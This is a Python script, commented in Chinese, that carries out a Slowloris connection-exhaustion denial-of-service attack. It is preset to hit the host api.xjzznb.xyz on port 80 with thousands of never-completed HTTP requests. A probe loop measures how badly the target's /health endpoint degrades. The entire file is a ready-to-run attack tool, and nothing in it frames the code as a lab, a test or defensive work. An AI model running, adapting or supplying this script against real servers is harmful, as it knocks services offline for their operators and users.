#!/usr/bin/env python3
"""
Slowloris / 连接池耗尽器 (单源即可压满 nginx worker_connections)

用法:
  python dos_slow.py --host api.xjzznb.xyz --port 80 --conns 3000 --duration 120 --drip 15

行为:
  对每个连接发送不完整的 HTTP 头 (GET ... + Host 行), 之后每 --drip 秒补一个
  "X-keep: n" 头, 永不发 \r\n\r\n, 让 nginx 为每个连接一直保留 worker 槽位。
  同时每个 10 秒用独立连接探测 /health 并打印延迟。

端口 80 是明文; 443 需要先 TLS 握手, 需要更多算力且 nginx 同样受限, 一般打 80 足够。
"""
import argparse
import asyncio
import socket
import ssl
import time


def fmt(d):
    return f"{d*1000:.0f}ms"


class Slow:
    def __init__(self, args):
        self.args = args
        self.conns = 0
        self.ok = 0
        self.fail = 0
        self.stop = False

    async def one(self, idx):
        args = self.args
        while not self.stop:
            try:
                if args.tls:
                    ctx = ssl.create_default_context()
                    ctx.check_hostname = False
                    ctx.verify_mode = ssl.CERT_NONE
                    r, w = await asyncio.wait_for(
                        asyncio.open_connection(args.host, args.port, ssl=ctx, server_hostname=args.host),
                        timeout=10,
                    )
                else:
                    r, w = await asyncio.wait_for(asyncio.open_connection(args.host, args.port), timeout=10)
                self.conns += 1
                # 发送不完整的请求头
                w.write(b"GET /" + args.path.encode() + b" HTTP/1.1\r\n")
                w.write(b"Host: " + args.host.encode() + b"\r\n")
                w.write(b"User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n")
                w.write(b"Accept: */*\r\n")
                await w.drain()
                n = 0
                while not self.stop:
                    await asyncio.sleep(args.drip)
                    n += 1
                    w.write(f"X-Keep-{idx}-{n}: v\r\n".encode())
                    await w.drain()
            except Exception:
                self.fail += 1
                await asyncio.sleep(1)

    async def probe(self):
        args = self.args
        while not self.stop:
            t0 = time.perf_counter()
            try:
                r, w = await asyncio.wait_for(asyncio.open_connection(args.host, args.port), timeout=6)
                w.write(b"GET /health HTTP/1.1\r\nHost: " + args.host.encode() + b"\r\nConnection: close\r\n\r\n")
                await w.drain()
                data = await asyncio.wait_for(r.read(200), timeout=6)
                code = data.split(b" ")[1].decode() if data.startswith(b"HTTP/") and len(data.split(b" ")) > 1 else "?"
                dt = time.perf_counter() - t0
                print(f"[probe] {code} {fmt(dt)} conns={self.conns}", flush=True)
                w.close()
            except Exception as e:
                print(f"[probe] ERR {type(e).__name__} {fmt(time.perf_counter()-t0)} conns={self.conns}", flush=True)
            await asyncio.sleep(3)

    async def run(self):
        args = self.args
        probe = asyncio.create_task(self.probe())
        tasks = [asyncio.create_task(self.one(i)) for i in range(args.conns)]
        t0 = time.time()
        while time.time() - t0 < args.duration:
            await asyncio.sleep(5)
            print(f"[{time.time()-t0:5.1f}s] conns_open={self.conns} fails={self.fail}", flush=True)
        self.stop = True
        probe.cancel()
        for t in tasks:
            t.cancel()
        await asyncio.gather(*tasks, return_exceptions=True)
        print(f"done opened_total={self.conns} fail={self.fail}", flush=True)


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="api.xjzznb.xyz")
    ap.add_argument("--port", type=int, default=80)
    ap.add_argument("--path", default="")
    ap.add_argument("--conns", type=int, default=2000)
    ap.add_argument("--duration", type=int, default=90)
    ap.add_argument("--drip", type=float, default=15.0)
    ap.add_argument("--tls", action="store_true")
    args = ap.parse_args()
    asyncio.run(Slow(args).run())
